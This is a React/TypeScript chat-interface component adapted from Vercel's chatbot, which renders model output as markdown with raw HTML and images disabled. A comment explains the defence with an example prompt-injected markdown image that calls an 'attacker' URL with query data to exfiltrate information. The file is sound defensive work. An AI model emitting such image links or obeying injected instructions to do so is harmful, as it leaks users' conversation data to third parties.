"use client";

/*
 * Adapted from vercel/chatbot `components/ai-elements/message.tsx` (commit a8989b5),
 * Copyright 2024 Vercel, Inc., Apache License 2.0. See frontend/THIRD_PARTY_NOTICES.md.
 * Changes: kept only Message, MessageContent and MessageResponse (Streamdown markdown);
 * dropped actions, branching and tooltips; user messages sit on a tinted surface; model output is
 * rendered without raw HTML or images.
 */

import type { UIMessage } from "ai";
import type { ComponentProps, HTMLAttributes } from "react";
import { memo } from "react";
import { defaultRehypePlugins, Streamdown } from "streamdown";
import "streamdown/styles.css";
import { cn } from "@/lib/utils";

export function Message({
  className,
  from,
  ...props
}: HTMLAttributes<HTMLDivElement> & { from: UIMessage["role"] }) {
  return (
    <div
      data-role={from}
      className={cn(
        "group flex w-full max-w-[95%] flex-col gap-2",
        from === "user" ? "ml-auto items-end" : "mr-auto items-start",
        className,
      )}
      {...props}
    />
  );
}

export function MessageContent({ className, ...props }: HTMLAttributes<HTMLDivElement>) {
  return (
    <div
      className={cn(
        "flex min-w-0 max-w-full flex-col gap-3 text-[0.95rem] leading-relaxed text-foreground",
        "group-data-[role=user]:rounded-lg group-data-[role=user]:border group-data-[role=user]:border-border group-data-[role=user]:bg-surface group-data-[role=user]:px-4 group-data-[role=user]:py-3",
        className,
      )}
      {...props}
    />
  );
}

// Model output is untrusted: no raw HTML (the default `raw` plugin is dropped and HTML is skipped)
// and no images, so a prompt-injected `![](https://attacker/?q=...)` cannot make the browser
// send data anywhere. Links keep Streamdown's confirmation dialog.
const SAFE_REHYPE_PLUGINS = Object.entries(defaultRehypePlugins)
  .filter(([name]) => name !== "raw")
  .map(([, plugin]) => plugin);

const SAFE_COMPONENTS: ComponentProps<typeof Streamdown>["components"] = {
  img: ({ alt }) => (alt ? <span>{alt}</span> : null),
};

export const MessageResponse = memo(
  function MessageResponse({ className, ...props }: ComponentProps<typeof Streamdown>) {
    return (
      <Streamdown
        className={cn("size-full [&>*:first-child]:mt-0 [&>*:last-child]:mb-0", className)}
        {...props}
        rehypePlugins={SAFE_REHYPE_PLUGINS}
        skipHtml
        components={{ ...props.components, ...SAFE_COMPONENTS }}
      />
    );
  },
  (previous, next) => previous.children === next.children,
);
